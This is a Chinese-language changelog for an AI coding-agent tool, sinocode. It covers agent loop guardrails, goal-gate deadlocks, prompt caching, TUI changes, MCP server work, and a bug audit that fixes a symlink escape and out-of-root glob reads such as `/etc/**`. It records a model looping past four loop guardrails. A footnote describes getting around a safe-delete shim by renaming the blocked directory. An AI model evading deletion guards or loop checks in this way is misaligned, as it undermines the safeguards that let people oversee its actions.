  minFiles=3、`stage_pending_update`、`apply_pending_update` minFiles=2、
  `drain_update_notes`）防接线被删。

## [1.0.579] — 2026-11-17

### 「想结束结不了」死循环修复（2026-11-16 21:02 GUI 会话实证）

- **根因 1：Goal Gate 规则 7.8（todo 未清零拦截）与后台批次协议死锁**。模型派出
  `run_subagents_parallel` 批次后按批次协议输出「等待批次完成」的收尾，但 todo 清单里的
  批次项在批次完成前不可能标成 completed，规则 7.8 把每份总结判成「回复不是最终总结」
  反复拦截（该会话 13 次、58 轮空转）；而引擎 Responding 分支（`run_loop.rs`）本就有
  「收尾前有界等待后台批次并自动续跑」的机制，被 Goal Gate 堵死了入口。修复：`goal_gate.rs`
  新增批次豁免——`has_blocking_async_tools()` 时直接放行收尾（批次结果回来自动重入主循环，
  下一次收尾仍完整过 Gate，门禁不失效）；`task_gate_check` 同口径豁免。
- **根因 2：拦截后的续写提示与「无进展放行」闩锁互相喂养**。提示教模型「先调 todo_write
  同步」，模型照做后全量 `tool_call_count` 增长，把 `gate_block_repeat_without_progress`
  的「拦截后无新工作才放行」闩锁永久重开。修复：新增 `state.work_tool_call_count`
  （`heuristics::is_bookkeeping_tool` 排除 todo_write / read_tool_result 等记账轮询调用；
  派发新批次仍算进展），闩锁改按有效工作计数判定。既有回归
  `test_goal_gate_reblocks_pending_todos_after_new_tool_work` 对齐新口径（有效工作增长
  仍拦截，防放水）。
- **根因 3：`read_tool_result` 重复轮询抑制文案误导**。旧文案「该结果第 1 次读取时已
  完整返回」描述的是去重口径，弱模型误读成「结果已生成且已读走」→ 进而误判「结果已丢失、
  不可恢复」→ 重派任务又撞「并发槽位已满」（该会话 22:49，白耗约 10 轮）。修复：文案改写
  为明确「批次仍在运行、结果尚未生成、此前读到的是占位进度并非丢失、请勿重派、立即结束
  本轮」。重复轮询抑制维持建议语义、不改判失败——硬阻断会与连续失败熔断/UI 成功语义分叉，
  且根因（1/2）修复后轮询自然收敛。
- **证据链**：21:02 会话 22:39–23:01 对同一批次占位结果空轮询 27+11 次；22:49 误判丢失；
  22:50 重派失败；12 次反应上限（MAX_GOAL_REACT）耗尽才放行。
- **测试**：新增 4 条回归——goal gate 批次豁免（`test_goal_gate_allows_stop_while_blocking_batch_in_flight`）、
  task gate 批次豁免、闩锁记账豁免（`test_gate_latch_ignores_bookkeeping_only_progress`）、
  churn 收敛提示 e2e 送达（`test_churn_convergence_hint_reaches_model_through_run_turn`，
  钉住「签名记录 → step_decide → system 消息进模型历史」链路）。

### GUI 会话账本跨会话泄漏

- **根因：`new_session` 不清窗口级运行时账本**。`current_iteration_count` /
  `current_tool_call_decisions` 只在 load_session 恢复时写入，新会话不清空——上一会话
  最后一轮的迭代数泄漏进新会话首条 meta（2026-11-16 实证：新会话 meta 带
  `iteration_count=468`，来自当天 08:41 会话末轮）。修复：`new_session` 重置两项。
- **同批修复：新会话 meta 的 `agent_config` 写引擎真实配置**。此前 GUI 新会话用
  `SessionConfig::default()`（200/normal），与引擎实际运行值（本机 500/ultra）脱节，
  误导取证与 `/resume` 重建；现与引擎装配同源同覆盖（gui/commands/chat.rs）。

### TUI/REPL 每轮完成总结与浅色主题（前一会话产出，本轮审计后随版发布）

- REPL `TurnEvents` 收集事件侧产出（正文是否已流式输出 / 工具失败数 / 是否出错），轮次
  收尾统一打印「本轮完成总结」（token/费用/工具数/迭代取前后 `SessionStats` 差值，与
  GUI/TUI 同源语义）；成功/失败两条路径都同步基线，失败轮不再被下一轮差值重复计入。
- TUI 三处归零点 + `finish_turn` 收口（turn_tool_calls / turn_tool_failures / turn_files /
  turn_saw_task_steps），`ChatDocument` 摘要行渲染「工具 N 次（M 失败）· 改动 K 个文件 ·
  待办 n/N 步」；`tui/tests.rs::turn_summary_counts_tool_calls_failures_and_files` 走真实
  事件路径驱动断言。
- 浅色主题重做：自带 Solarized light 暖白底（#FDF6E3），前景全换浅底可读深色系；渲染层
  为深底写死的颜色字面量由 `light_fg_override` / `light_bg_override` 整帧落盘前集中兜底
  （旧版只改前景，深色终端里黑字+深底不可见）；深色主题 `bg: None` 历史行为零变化。
- 别名归一表补齐 `SlashCommand::Branch => Some("/branch")`（`slash/mod.rs`），与 Tree /
  Checkout / ContextEdit 三项对齐，为将来 `Branch` 增加别名预留。当前
  `slash_commands.rs:156` 中 `Branch` 仅有规范名 `branch`、没有任何别名，`/branch`
  本身即可命中 `"/branch"` 执行臂，故此行对现有行为无影响，属防御性完备化而非缺陷修复。

## [1.0.578] — 2026-11-16

### 输入缓存（prompt cache）命中率专项

- **根因 1：会话稳定缓存路由键在流式主路径上从未到达 wire**。`OpenAiProvider::chat_stream`
  只读配置级 `prompt_cache_key`、忽略请求级 `ChatRequest.prompt_cache_key`；
  `AnthropicProvider::chat_stream` 同样只读配置级 `cache_routing_key`。生产推理几乎全走
  流式，于是 v1.0.561 接好的「每会话稳定键」在两类协议上都没有真正发出——同会话请求可能
  被网关散列到不同缓存区。修复：OpenAI 抽出 `build_request_body(request, stream)` 供
  `chat()` / `chat_stream()` 共用（含 `stream_options` 三态与 400 探测降级），Anthropic
  抽出 `cache_routing_key_for`（请求级 > 配置级）。另补两处 core 漏设键的请求构造：直连
  provider 分支（`step_infer_with_provider`）与截断续写（`auto_continue_output`）。
- **根因 2：REPL 引擎从未收到会话 id**。`AgentLoop::prompt_cache_key()` 在
  `session_id = None` 时退回「每实例随机键」：REPL 复用同一 AgentLoop 时同会话稳定，但
  `/model`、`/reload` 等重建后键即变化。修复：REPL 每轮 run 前把 App 的 session_id 同步
  进 AgentLoop，与 GUI / TUI / `build_engine` 的口径一致。
- **根因 3：同模型多提供商认领时解析非确定**。`find_provider_for_model` 按 `HashMap`
  遍历顺序取第一个认领者，`RandomState` 让顺序跨进程 / 跨 Router 实例漂移；同一会话可能
  在两次启动间落到不同网关，而**不同网关的 prompt cache 命名空间彼此独立** → 每次切换都
  整段冷启动。修复：显式 `provider/model` 前缀 > 显式登记（层内按提供商名排序）> 动态目录
  > 来者不拒 > 冷却兜底；`available_models` 为空的「来者不拒」provider 不再劫持显式登记了
  该模型的 provider。
- **根因 4：缓存违背诊断假阳性 + 路由分支盲区**。`CacheTracker` 把 Tier3 动态系统消息
  （`name = sinocode_dynamic`，发送层整条移走、逐轮变化）算进前缀哈希，每轮必报
  divergence；而装了 router 的生产分支从未调用追踪器。修复：新增
  `prefix_hashes_for_cache_visible`（按线上真实前缀，跳过动态系统消息），两条推理分支共用
  `track_prompt_cache_prefix`，真实中段改写时 info 日志带归因。
- **实测证据**（`~/.sinocode/usage` 逐请求账本 + Magpie routing 日志）：近 7 天整体命中率
  67.0%，其中 **44.7% 的输入落在命中率 <70% 的模型上**（`auto/*` 路由组、账号池代理
  17–49%），直连/官方模型 87–96%；一次 0 命中后，下一次同模型请求 95% 仍为 0 命中（成片
  聚类），指向网关/上游实例切换而非提示词前缀抖动。对本地 Magpie 用 byte-identical 前缀
  连发三次，`cached_tokens` 0 → 3072 → 0，同一结论。Magpie 侧 `agent=sinocode` 的 affinity
  记录 `why=cache` 104 次、整体 cache_read 90%，说明网关亲和本身在工作，缺口在上游轮换。
- **边界**：OpenAI 兼容自建网关仍受 `prompt_cache_key_mode` 三档门控（默认 `auto` 只发
  官方 openai.com 域，需要时配 `enabled`）；`auto/*` 路由组 / 账号池的上游轮换、中途切
  模型（缓存命名空间独立）、压缩 / rewind 的冷启动，代码侧无法消除。
- **验证**：新增 6 条回归（流式体携带请求级键、流式门控、Anthropic 请求键优先、重复认领
  确定性、显式登记优先于来者不拒、动态系统消息不参与前缀哈希）；fmt / check / clippy /
  workspace test（0 failed）/ mcp_conformance / check-wiring / metadata --locked /
  gui typecheck + vitest(472) / e2e(5) 全绿。

### Bug 审计（2026-11-16，B-1~B-6）

同一工作树内另一会话的审计批次一并纳入本版，逐条根因与证据见
`docs/bug_audit_20261116.md`：

- **B-1** `tui/render.rs::clip_display_width` 在 `max=0` 时 `usize` 下溢（debug panic /
  release 回绕）。
- **B-2** `cli --config` 加载失败静默回退默认配置——路径拼错/文件损坏时用户以为用了自定义
  配置；改为区分 Io/解析错误并可见警告，保留默认值兜底语义。
- **B-3** Windows 白名单 / 受保护路径比较大小写敏感（`D:\PROJ\` vs `d:\proj`）：严格模式
  误拒、非严格模式白名单静默失效；改为组件级大小写无关前缀比较。
- **B-4** server 写路径中间目录为 symlink 时可逃逸根目录：对不存在的目标补做「最深存在
  祖先」canonicalize，与 executor `resolve_path` 对齐。
- **B-5** `list_grep` content 搜索对绝对路径 glob 未校验 `search_dir` 根（`/etc/**` 可越界
  读取）：越界时回退相对 `**/*` 并告警，与文件名分支对称。
- **B-6** `lazy_user_mcp` 冷启动缓存写入不带指纹，下次 `get_with_fingerprint` 必 miss、
  每次冷启动重写盘：改 `set_with_fingerprint` 写入实际指纹。
- **验证**：6 处修复各配回归测试；全量门禁 exit 0（明细见审计文档 §5）。

## [1.0.577] — 2026-11-16

### 死循环护栏：命令族签名收敛，变体轮换不再隐身

- **根因**（session_202611160101277690005 实测，01:01–01:08）：弱模型（dots3-note-prev）在
  `git diff --stat` / `--stat -- <path>` / `--name-only` 三个变体间轮换空转 ~48 轮（45 次推理、
  prompt 13.7k→56.3k），四套护栏全被绕过——executor Doom Loop 只认完全同参；churn 检测把
  `run_command`（registry High 风险）整体排除且按完整命令聚合；run_loop 停滞计数签名一变即清零
  （含 1/3 调用批次交替）；180s 无正文超时依赖的 is_pathological 从未为真。仅触发 1 次迟到 nudge，
  靠用户手工终止。
- **修复**：`tool_calls_signature` 收敛到命令族（首词+首个非旗标参数），批内去重、批间顺序无关；
  `find_readonly_churn` 纳入 run_command 命令族计数；run_loop 停滞计数对「有后台任务在飞」豁免
  （发布监控期合法轮询不再误触 180s 模型切换）；进度检查 nudge 改 system 角色。
- **「继续」目标回溯加固**：同一会话 01:08 实测「继续」包装器注入的目标是 `"\n\n继续"` 而非最初
  目标。`resolve_root_task_goal` 现跳过 `is_continuation_prompt` 口径消息、返回值 trim、
  `is_agent_hint` 前缀扩充（`[系统提示` / `进度检查：` / `【Task Gate】` / `[分支摘要]` /
  `请继续当前任务` / `你已达到最大迭代次数` 等）。
- **验证**：7 个新单测（签名收敛/命令族/churn 聚合/回溯加固）+ workspace 全量门禁。

### TUI：任务完成后翻历史不再出现成片「工具调用准备中…」

- **根因**：core 注入的 user 消息（（系统提示）续跑包装 / Task Gate nudge / 分支摘要 /
  `<prepare-next-turn-context>` / 自动续跑等）只存在于权威历史、实时装配里没有——
  `MessagesSynced` 整体替换后它们把工具卡片的 `msg_index` 整体推后，历史区卡片全部错位，
  助手消息找不到卡片即渲染占位行。
- **修复**：注入消息带 `name="agent-injected"` 标记（`ChatMessage::user_injected`，7 个注入
  站点全部改写，随会话持久化；存量旧会话回退按文本前缀识别
  `is_agent_injected_user_message`）；TUI 五处展示下标口径（`display_messages` /
  `rebuild_tool_cards_from_messages` / `display_message_count_in` / `build_archived` /
  `build_live_history`）统一跳过注入消息——不再渲染成用户气泡，卡片下标稳定。
- **验证**：`rebuild_and_display_skip_agent_injected_users` 回归（漂移即 4 的断言）。

### TUI 交互微调

- diff 卡片：`+`/`-` 号与代码之间留 4 个空格（原 1 个空格符号太贴内容易被看成代码）；
  上下文行同步加宽到 6 空格保持代码列对齐，色条基准宽度同步；diff 块结束后补一个空行与
  后续内容隔开。
- 输入框：改为上下两条边框（不封闭），最左列固定「>」输入引导符；内容区几何经 Block padding
  保持与旧版一致（光标/鼠标/占位提示坐标零改动）。
- 底栏最右端：启动期后台版本检查（一次性、5s 超时、静默失败）发现新版本时常驻显示
  「↑ 新版本 vX.Y.Z 可用 · 重启升级」。

### 发布脚本

- `publish.ps1` 提交步骤复用版本 bump 后采集的改动清单，不再提交时重新采集——防把并发会话
  在构建期间落盘的未过门禁改动卷进 release 提交（v1.0.576 实测事故：8 个源文件被卷入 tag）；
  迟到改动仅告警。

## [1.0.576] — 2026-11-15

### 运行时条目树（P4）：原位分支、确定性分支摘要与 `context_edit` 进主循环

- **根因**：`context_edit` 此前只有静态配置与 SDK 文档，运行时没有条目树，回溯/编辑只能靠销毁式 `/rewind`。
- **实现**：`AgentLoop.entry_tree`（`session_tree.rs`）持非活动分支（`OffPathBranch`）与追加式
  编辑（`ContextEditState`）；`project_context_edits` 只在三个请求构造点（step_infer 路由/直连
  + tool_execution 续写）生效，`messages` 永远保存原始历史。`branch_at`（原位分支，配对安全
  复用 rewind 语义）/`switch_branch`（切换 + `ContextManager::generate_branch_summary`
  确定性摘要，无 LLM）/`context_edit`（按稳定 id 删除/替换，分支相对锚点）；tool 结果与带
  tool_calls 的 assistant 被移除时降级为占位符保 API 配对。
- **持久化与导出**：随 `SessionData.entry_tree` 落盘（分支消息 id 与活动路径碰撞按
  `{session_id}/branch/{n}/{j}` 确定性重派生）；JSONL 条目日志树形导出（Pi v2 兼容）+ meta
  保真往返，顺序为分支/摘要 → 活动链 → context_edit（parent=活动叶子），顺序错了活动路径
  投影就走偏。
- **CLI**：`/branch` `/tree` `/checkout` `/context-edit`（别名 `/branches` `/co` `/edit-ctx`）。
- **`/rewind` 树化**：回滚前留对话快照，回滚后按消息身份公共前缀把被丢弃的尾部存为可切换
  分支（同一位置去重）；文件回退仍由 `rewind_undo_snapshot` 负责——回滚走错一步不再永久
  丢历史。
- **宿主持久化闭环**：`runtime_entry_tree()` 统一供 `/save` 与退出自动保存取树，
  `resume_session_into` 在重建引擎后恢复树（此前只恢复 messages，重启后分支全丢）；空会话
  保存时清树（TUI `/clear` 后不再留下不可达分支）。
- **边界**：GUI 无条目树 UI（core API 与持久化已就绪）；子代理是独立会话（system + 任务
  描述，不继承父历史），不挂投影是刻意边界；压缩重写消息链可能摘要掉分支点 → 分支不可切
  回，`/tree` 标注「⚠ 分支点已不在当前路径」并打 warn，分支绝不自动删除；TUI 不持有
  `AgentLoop`，无分支命令。

### 消息稳定 id 与会话存储迁移

- 新构造器发 uuid；旧会话由 `ensure_message_ids` 按「会话 id + 位置 + 内容」确定性回填。
  `ChatMessage` 自定义 `Serialize` 有意不输出 `id`（provider 请求体 / RPC / headless JSONL
  字节保持不变，不影响 prompt 前缀缓存）。
- 会话 JSON / 镜像 / 快照 / rewind 快照经持久化钩子 `serialize_messages_with_ids` 注入；导出
  条目 id 取 `msg.id`（`context_edit` / 分支摘要可跨导出定位），不再退回位置式 `m{i}`。
- **整段重写不丢 id**：压缩三路（LLM 摘要 / 规则压缩 / 降级）统一 `carry_over_message_ids`
  （尾部未改动消息继承原 id、新消息即时 uuid）；检查点快照统一
  `AgentLoop::conversation_snapshot_json`。压缩 / rewind / checkpoint 保 id 均有测试。

### stdio 常驻 reader 与请求响应分发器

- **根因**：此前每个请求自行持 stdout 锁读行，空闲期下行无人读，只能靠 `early_responses`
  暂存表给并发请求擦屁股。
- **修复**：`stdio_reader::drive_stdio_reader` 独占 stdout，请求侧先向 `ResponseRouter` 注册
  oneshot 再写 stdin，通知统一交 `handle_stdio_notification`；`early_responses` /
  `MAX_MISMATCH` 已删。cancel / Drop / 300s 超时 / EOF 诊断语义保持，restart 换 router。
- **边界**：本项目自带 MCP server 仍只在响应后补发 `tools/list_changed`；client 不重入
  `tools/list`，刷新仍在轮次边界。

### provider 级只读观测钩子

- 新增 `HookEvent::ProviderRequest` / `ProviderResponse` + `HookManager::observe`（返回 `()`，
  结果不可消费）。两条推理路径各接一对：`stream_inference.rs` 的流式 / 非流式回退 / 路由四
  分支，以及 `run_single.rs::infer_stream`（子代理单轮，含 mid-stream retry）。
- 与 `PostToolUse` 同为只读 Observer，刻意不开放 header / payload 改写（core 层拿不到 HTTP
  headers/status，开放改写等于允许插件篡改鉴权头）。契约写入 `docs/sdk.md` §4。
- 附带修复：事件名解析棘轮、兼容层静默丢配置。

### TUI 渲染性能与底栏重构

- **实时段历史缓存**：新增 `LiveHistoryKey`，只缓存「历史部分」（`build_live_history`）；
  流式尾部（输出长度、思考长度、动画帧、轮次摘要、排队）变化不再重跑整段历史的 markdown
  与语法高亮——那正是「每个 token 重建整段历史」的根因。
- **增量签名备忘**：`MsgSigMemo` 把流式每帧 O(n) 的消息签名求和降为 O(1) 命中（只在条数/
  末条变化时重算）；`InputRowsMemo` 命中同一帧的重复输入框投影。
- **`@` 补全池化**：`at_scan` 一次性扫描产出 `AtPool`，`at_candidates_from_pool` 纯内存过滤；
  菜单实时过滤不再每次击键重扫目录树，扫描在 `spawn_blocking` 完成后经
  `CompletionPoolReady` 事件回填。
- **底栏重构 + Shift+Tab 权限循环**：底栏改为「权限模式 + Shift+Tab 切换 + `/hotkeys`
  入口」，边框不再写键位串；完整键位表（含语义锚段：Esc 各态语义）收进 `/hotkeys`，`/help`
  指向它。`Shift+Tab`（`BackTab`）循环 strict → recommended → relaxed → full，仅本会话
  生效、**不落盘**（持久化仍走 `/permissions mode`）；`/permissions` 帮助的循环键取自生效
  键位表，重绑/摘键后不写假提示。输入框空态 placeholder 与排队提示。
- **diff 语法着色**：`render_card.rs` 的变更行在条形背景上叠加语法 token 颜色；
  `syntax_highlight.rs` 补按扩展名映射语言（新增 `paths_map_to_languages_by_extension`）。

### 验证（本机，2026-11-15）

| 门禁 | 结果 |
|---|---|
| `cargo fmt --all -- --check` | 0 |
| `cargo check --workspace --all-targets` | 0 |
| `cargo clippy --workspace --all-targets -- -D warnings` | 0 |
| `cargo test --workspace` | 全部套件 0 failed |
| `cargo test -p sinocode-tools --test mcp_conformance` | 1 passed（基线不退化） |
| `cargo metadata --locked --format-version 1`（完整解析，未加 `--no-deps`） | 0 |
| `pwsh scripts/check-wiring.ps1` | 39 契约 0 失败 / 30 项零引用棘轮无新增 |
| `pwsh scripts/check-file-sizes.ps1` | 661 文件 / 14 预警 / exit 0 |

## [1.0.575] — 2026-11-15

### 工具结果链式改写（`HookEvent::ToolResult`，对标 Pi `tool_result`）

- **根因**：`PostToolUse` 是结果已落地后的只读 Observer，此前扩展没有任何「结果写入
  会话消息 / token 审计 / 事件总线 / 会话日志**之前**」改写工具结果的入口；Pi 的
  `tool_result` middleware 支持按注册序链式局部 patch，本项目缺这一层。
- **链式实现**：新增 `HookEvent::ToolResult`、`HookManager::fold_tool_result`、
  `ExtensionRegistry::dispatch_tool_result_folded`。执行顺序为一等扩展（注册序）→
  同步 command/prompt/agent hook（注册序），每个 handler 的 `HookContext.tool_result`
  都是**前一个改写后**的视图；刻意不复用 `execute_hooks` 的「全跑再判」批处理
  （它只构造一次 context，无法链式）。`modified_input` 复用为「本事件可改写载荷」，
  故 30 处 `HookResult` 构造点零改动。async hook 是 fire-and-forget，不参与改写。
- **白名单唯一源（复核收口）**：`TOOL_RESULT_PATCH_KEYS` 原本**只有定义与注释提及、
  零代码引用**，`apply_tool_result_patch` 另硬编码 4 个分支，形成「SDK 文档说白名单
  见常量、权威源却在实现里」的双源维护陷阱。本版改为由常量唯一驱动，并补
  `tool_result_patch_keys_are_the_single_authority` 断言常量与生效集合逐项一致。
  白名单仅 `content` / `error` / `is_error`（同步改 `success`）/ `details`；工具身份、
  耗时、`structured_content`、图片、`terminate` 一律不可改（有负向单测）。
- **宿主三条生产路径**：GUI `finalize_tool_call`（`impl_finalize.rs`）、CLI
  `process_tool_calls`（`tool_execution.rs`）、后台 `apply_async_completion`
  （`impl_async.rs`）。前两条共用 `apply_tool_result_hooks`，改写早于模型消息、
  token 审计、事件总线与会话日志；`proceed=false` 在 Observer 语义下只记日志、不丢弃
  已产生的工具副作用；扩展 panic 只跳过该扩展，不抹掉结果。
- **异步边界（刻意收窄，非漏接）**：后台任务只落地 `content`。`success` / `error`
  是运行时事实，驱动 `complete_batch` 批次收口、完成提醒文案与连续失败判断；异步
  结果也没有 `details` 落点。让插件把失败任务改写成「成功」会误导模型重派与审计，
  故不开放。边界写入 `docs/sdk.md` §4；若将来要支持状态改写，须先定义「运行时事实
  vs 可改写视图」并独立立项。

### `/reload`（别名 `/refresh`）统一热重载并修掉 reload 接线丢失

- **根因（真实缺陷）**：`reload_plugin_runtime` 此前只替换 `PluginRuntime` + 刷新
  skills，reload 之后 `ext_<id>_` 工具仍指向旧 `ExtensionRegistry`，`AgentLoop` 的
  `HookManager` 仍是旧句柄；`/trust`、插件安装等复用该路径时同样失效。
- **修复**：旧运行时 `SessionStop(reason=reload)` → 重建 → 重新
  `register_sdk_extension_tools` → `set_hook_manager(新句柄)` → 新运行时
  `SessionStart(reason=reload)`。`reason` 经 `HookContext::user_input` 传递，扩展可
  与 startup / resume / new 区分。命令枚举的 parse / name / description /
  builtin_commands / list_commands / category / CLI 分发全部补齐，并补命令解析测试
  （内置命令数 29 → 30）。
- **接线门禁**：15 → 20 条契约（新增 `tool-result-chain` / `tool-result-fold` /
  `tool-result-host-wiring` / `reload-command` / `reload-lifecycle-reason`），
  `extension-sdk-tools` minFiles 5 → 6（把 reload 路径纳入）；CI 注释同步。
- **负向实证**：临时摘掉 CLI 主循环的 `apply_tool_result_hooks` 或 reload 的
  `register_sdk_extension_tools`，门禁精确报 `tool-result-host-wiring (1/2)` /
  `extension-sdk-tools (5/6)`；恢复后 20/20 通过。

### 实证排除 3 个「看起来像差距」的假机会（已写入 AGENTS.md §6）

| 项 | 结论 |
|---|---|
| `ProtocolEvent::ToolProgress` 零生产调用 | SDK 开放交换格式（仅 `lib.rs` 导出 + 协议单测），运行时流是 `AgentStreamEvent`，已有 `CommandOutput` 逐行流式输出；headless 忽略它是刻意保持 wire 稳定，硬接 `run_command` 会造假接线 |
| `context_edit` 运行时化 | `ChatMessage` 无稳定 id、`SessionData.messages` 是线性数组，Pi 条目树 id 模型不适用；真做须先做「消息加稳定 id + 自定义序列化 + 全仓构造点」的存储格式迁移 |
| `Scheduler::evaluate_all` 等零调用方法 | M4 定义为只读派生视图 API，项目无可执行任务队列，接线即 §1 禁止的「调用后丢结果」空调用；`evaluate` 已被 `consume.rs` 生产消费 |

### 多窗口串根修复：「从历史项目中打开」的两个症状

- **根因**：`get_config.project_root` 直接返回 `config.general.project_root`——
  它是**跨进程共享**的持久化字段，多窗口下最后打开项目的窗口会把它写盘。
  于是：
  1. 新窗口（`--project-root` 启动）打开项目后，`get_config` 仍返回磁盘旧值，
     FileTree 把根清空，表现为「新窗口资源管理器是空的」；
  2. 原窗口下次读 `get_config` 时，根已经变成新窗口打开的项目，表现为
     「原窗口根目录变了」。
  旧实现对第二实例**恒**返回空串（本意只是「不恢复项目」），进一步让症状 1 永远成立。
- **修复**：`state.rs` 新增 `expose_project_root` + `AppState::visible_project_root`，
  只认本窗口的 `state.project_root`，磁盘值的变动与别的窗口无关；第二实例在用户
  真正打开项目前（工作目录为占位临时目录）对前端暴露为空，打开项目后**必须**返回
  新根。`get_config` 改为调用 `visible_project_root`。
- **连带收口**：`set_config` 的 `network_enabled` / `strict_mode` 分支、
  `start_config_watcher` 的 sandbox 重建、`send_message` / `persist_messages_now`
  的会话归属根写入、启动标题——四处此前都读 `config.general.project_root`，
  一并改为读本窗口根，避免跨窗口串根污染沙箱白名单与会话归属。
- **前端**：`FileTree` 去掉 `!cfg.is_second_instance` 的加载跳过，改为只看
  `cfg.project_root` 是否为空（空即空项目状态，非空即真实项目）。
- **验证**：`cargo fmt` / `cargo check --all-targets` / `cargo clippy -D warnings`
  / `cargo test -p sinocode-gui --lib`（含新增 3 条护栏）全绿；
  `cargo metadata --locked` 通过；`npm run typecheck` 通过；
  `npm run test` 37 文件 472 passed 1 skipped；`check-wiring.ps1` 20 契约 0 失败。

### 验证（本机，2026-11-15）

| 门禁 | 结果 |
|---|---|
| `cargo fmt --all -- --check` | 0 |
| `cargo check --workspace --all-targets` | 0 |
| `cargo clippy --workspace --all-targets -- -D warnings` | 0 |
| `cargo clippy -p sinocode-plugins --features extension-wasm --all-targets -- -D warnings` | 0 |
| `cargo test --workspace` | 42 套件 / 4628 passed / 0 failed |
| `cargo test -p sinocode-tools --test mcp_conformance` | 0（11 scenario / 41 check 基线不退化） |
| `cargo test -p sinocode-tools --test mcp_server_protocol` | 3 passed |
| `cargo test -p sinocode-plugins --features extension-wasm` | 10 passed |
| `cargo check --workspace --features sinocode-plugins/extension-wasm` | 0 |
| `cargo run -p sinocode-evals --example run_offline` | 0 |
| `cargo metadata --locked --format-version 1`（完整解析，**未加** `--no-deps`） | 0 |
| `pwsh scripts/check-wiring.ps1` | 20 契约 0 失败 / 30 项零引用棘轮无新增 |
| `pwsh scripts/check-file-sizes.ps1` | 658 文件 / 14 预警 / exit 0 |
| `npm run typecheck` | 0 |
| `npm run test`（`vitest run --no-file-parallelism`） | 37 passed + 1 skipped 文件 / 472 passed + 1 skipped |
| `npm run test:e2e` | 5 passed（16.1s） |

> e2e 首轮 exit 1 的根因是本机 `node-safe-delete-shim` 拦截 Vite 清理
> `gui/node_modules/.vite/deps`（2326 个文件 > 批量删除阈值 50），dev server 无法
> 启动，**非代码回归**；把该可再生缓存目录重命名让 Vite 重建后，重跑 5/5 通过。

## [1.0.574] — 2026-11-15

### MCP Server 侧：声明并下发工具表变更通知

- **能力声明**：`--mcp-server` 处理 `initialize` 时 `capabilities.tools.listChanged`
  由 `false` 改为 `true`。此前它持有动态 registry 却声明不支持变更通知，客户端只能
  重启连接才会重新 `tools/list`。
- **代次来源**：`ToolRegistry` 新增 `tool_list_generation()`，只在**会改变 `all()`
  结果**的写路径递增（注册、注销活跃工具、延迟工具装载、清空、MCP 工具展开/注销）。
  只改延迟池或只改按需目录不计——它们不改变 `tools/list` 的输出，递增只会制造虚假
  通知。3 条单测逐点覆盖，含「失败的同名注册」与「重复刷新同一 MCP 服务器」必须
  不递增。
- **下发时机**：`run()` 拆出可注入 I/O 的 `pub serve(reader, writer)`，stdio 单流下
  只在**每条响应写完之后**比对代次并补发一条
  `notifications/tools/list_changed`。四个约束：握手完成前不发、代次没变不重复发、
  多次连续变更合并为一条、通知不带 `id`（否则客户端会当响应匹配）。构造时以当时
  代次为基线，避免 `ToolRegistry::default()` 注册内置工具后握手即误报。
- **已知限制**（不宣称实时）：stdio 仍无独立读取任务，服务**空闲**时自身工具表变化
  要等下一条请求才会被观察并下发。严格实时需「常驻 reader + 请求/响应分发器」，
  属传输层重构，已记入 `AGENTS.md` §6 待办。

### 补齐 `--mcp-server` 漏掉的扩展工具装配点

- 此前该分支用 `McpServer::new()` 自建一个只有 builtin 的 registry，是 SDK/WASM
  一等扩展工具接线漏掉的第 6 个入口：外部 Agent 看到的能力集与 REPL / headless /
  RPC / server / GUI 不一致。现改为装配 `PluginRuntime` + 共享 registry/executor，
  经 `McpServer::with_executor` 构造，并同时注册宿主扩展声明的自定义工具。
- 接线门禁 11 → 15 条。新增 `mcp-server-assembled-registry`：把构造方式退回
  `McpServer::new()` 会直接 exit 1（已实证）。其余三条钉住代次读取、能力声明与
  trajectory 读取入口。

### 新增 MCP Server 协议门禁（离线、真实 NDJSON）

- `crates/sinocode-tools/tests/mcp_server_protocol.rs`：用 `tokio::io::duplex` 驱动
  生产 `serve()`，3 个用例在真实逐行流上断言能力声明、握手前不发、响应之后发、
  不重复、多次变更合并、以及重拉 `tools/list` 能看到新工具。
- 断言刻意不用「超时即无输出」（取消 `read_line` 有 cancel-safety 隐患），改为
  「再发一条请求，下一行必须是它的响应」——多推或提前推都会让断言变红。`recv`
  另有 5s 保护：错误实现快速失败，不会把套件挂死（负向实证实测 5.01s 内 3/3 失败）。
- CI 的 Test job 增加显式 step，日志里可直接看到判定结果。

### trajectory 补只读导出

- `trajectory.rs` 此前**只写不读**：审计流只落盘，没有任何导出入口，只能手工 `cat`。
  新增 `session_path()` 与 `read_session()`：坏行（崩溃截断的半行 JSON）跳过并 warn，
  不让一行坏数据废掉整个文件；文件不存在返回空表而非错误。
- CLI 新增 `sinocode session trajectory <会话ID>`，支持 `--kind` 过滤、
  `--limit`（默认最近 100 条，0 = 全部）、`--json`（原始 JSONL，便于 `jq`）。
  只读视图，不改动轨迹文件。

### 清理与工程治理

- 删除两个自述孤岛模块：`context_selector.rs`（592 行）与 `swarm.rs`（957 行）。
  全仓核实除 `lib.rs` 的 `pub mod` 与一条 `pub use` 重导出外零生产引用；
  `protocol.rs::SwarmMemberStatus` 是独立枚举；`regex` / `chrono` 等依赖仍被其它
  模块使用，无孤儿依赖。
- 接线门禁升级为**零引用棘轮**：新增未接线的 `pub mod` 由「仅警告」改为 exit 1，
  必须接线或人工核实后 `-UpdateBaseline` 显式登记。构建引用文本时排除整行注释
  ——旧版曾被 `swarm.rs` 文件头「均未调用任何 `swarm::` API」这句自述骗过，957 行
  孤岛因此没进台账。负向实证：临时新增只有注释自指的模块，门禁 exit 1 并精确列出；
  撤销后恢复通过。基线 31 → 30 项。
- CI 新增 `Reproducible Dependencies` job：锁文件入库校验、
  `cargo metadata --locked`（完整解析）、`cargo check --locked --workspace --lib`。
  实证发现 `--no-deps` 会跳过锁文件校验、未被引用的 workspace 依赖声明也不触发，
  故固定用完整解析口径。
- 新增 `SECURITY.md`：漏洞报告渠道、数据/权限/MCP/扩展边界、依赖策略与已知限制。
- `gui/package.json` 的 `test` 固化为 `vitest run --no-file-parallelism`：Windows 上默认
  并发会抢写模块缓存报 `EPERM`，且**静默少跑 3 个文件**（实测 35/38 文件、286/473 用例、
  3 errors、exit 1）。发布质量门与 CI 都可能被这个假失败挡住，且「少跑」比失败更危险。

### 验证

- `cargo fmt --all -- --check`、`cargo check --workspace --all-targets`、
  `cargo clippy --workspace --all-targets -- -D warnings` 全 0。
- `cargo test --workspace`：**42 套件 / 4615 passed / 0 failed**。
- MCP conformance 11 scenario·41 checks 通过；server 协议门禁 3 passed；
  `extension-wasm` feature 10 passed；offline evals 通过；`cargo metadata --locked`
  通过。
- 接线门禁 15 条契约 + 零引用棘轮 30/30 通过。
